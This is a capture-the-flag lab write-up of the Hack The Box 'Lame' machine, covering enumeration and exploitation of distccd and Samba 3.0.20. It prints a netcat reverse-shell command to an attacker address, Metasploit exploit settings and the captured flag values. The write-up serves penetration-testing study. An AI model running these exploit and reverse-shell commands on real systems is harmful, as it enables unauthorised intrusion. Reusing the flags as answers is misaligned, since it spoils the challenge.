# Enumeration

| Property            | Value                       |
| ------------------- | --------------------------- |
| IP                  | 10.10.10.3                  |
| OS                  | Linux lame 2.6.24-16-server |
| Architecture        | i686                        |
| Ports               | 21,22,139,445,3632          |
| Domain              | hackthebox.gr               |
| Hostname            | lame                        |
| Web server          |                             |
| Web server language |                             |

## Foothold
Initial enumeration
- Interesting ports: 21,22,139,445,3632
- FTP allows anonymous login (vsftpd 2.3.4)
- SSH version OpenSSH 4.7p1
- SMB v3
- Port 3632 is "distccd v1 ((GNU) 4.2.4 (Ubuntu 4.2.4-1ubuntu4))"

FTP
- vsftpd 2.3.4 -> `searchsploit vsftpd` finds public exploit for this version -> seems to be a backdoor with default credentials, but I couldn't exploit it
- No upload as anonymous:anonymous

SMB
- Samba 3.0.20-Debian
- `enum4linux-ng -A $ip` finds 35 users and shares
- Interesting shares: `print$`, `tmp`, `opt`
- `smbmap -u '' -p '' -H $ip` reveals we have write access on `tmp` -> access with `smbclient -U '%' //$ip/tmp`
- `searchsploit samba` finds `Samba 3.0.20 < 3.0.25rc3 - 'Username' map script' Command Execution (Metasploit)` -> use `msfconsole` and `search samba 3.0.20` to find the same exploit, which can be run for root access

distccd
- `nmap -p 3632 $ip --script distcc-cve2004-2687 --script-args="distcc-exec.cmd='id'"` finds that the machine is vulnerable
- Find [online exploit](https://gist.github.com/DarkCoderSc/4dbf6229a93e75c3bdf6b467e67a9855) on [the distccd HackTricks page](https://hacktricks.boitatech.com.br/pentesting/3632-pentesting-distcc) 
- `python2 distccd_cve2004_2687.py -t $ip -c id` works!
- `python2 distccd_cve2004_2687.py -t $ip -c 'nc 10.10.14.9 443 -e /bin/bash'` gives us a shell as `daemon` when listening with `nc -lvnp 443`
- Can browse to /home/makis and get user.txt

Commands
```bash
nmap -T4 -sS -p- $ip
nmap -T4 -sS -p 21,22,139,445,3632 -A -oN nmap.txt $ip
nmap -T4 -sV --script vulners -p 21,22,139,445,3632 $ip

ftp anonymous@$ip
searcshploit vsftpd
enum4linux-ng -A $ip
smbmap -u '' -p '' -H $ip
smbclient -U '%' //$ip/tmp
nmap -p 3632 $ip --script distcc-cve2004-2687 --script-args="distcc-exec.cmd='id'"
searchsploit samba 3.0.20
```
## Privilege escalation


Commands
```bash
```
# Data
Users

| Username | Password | Email |
| -------- | -------- | ----- |
| www-data |          |       |
| backup   |          |       |
| list     |          |       |
| user     |          |       |
| distccd  |          |       |
| msfadmin |          |       |
| service  |          |       |
| makis    |          |       |

# Exploitation commands
```bash
msfconsole
use multi/samba/usermap_script
set LHOST 10.10.14.9
set RHOSTS 10.10.10.3
run
```

# Flags

| user.txt | 6b4045786e42c1f7b538ab77dda0e515 |
| -------- | -------------------------------- |
| root.txt | 03bd7071178ca1fd77c5a85be6bf23d7 |
# Lessons learned
Misc
- Can run old Python versions by using, e.g., `python3.12 -m venv venv` or a `docker` container
- Python2 virtual environment creation
	- `python3 -m venv venv`
	- `venv/bin/pip3 install virtualenv==20.21.1`
	- `venv/bin/virtualenv -p /usr/bin/python2 py2env`
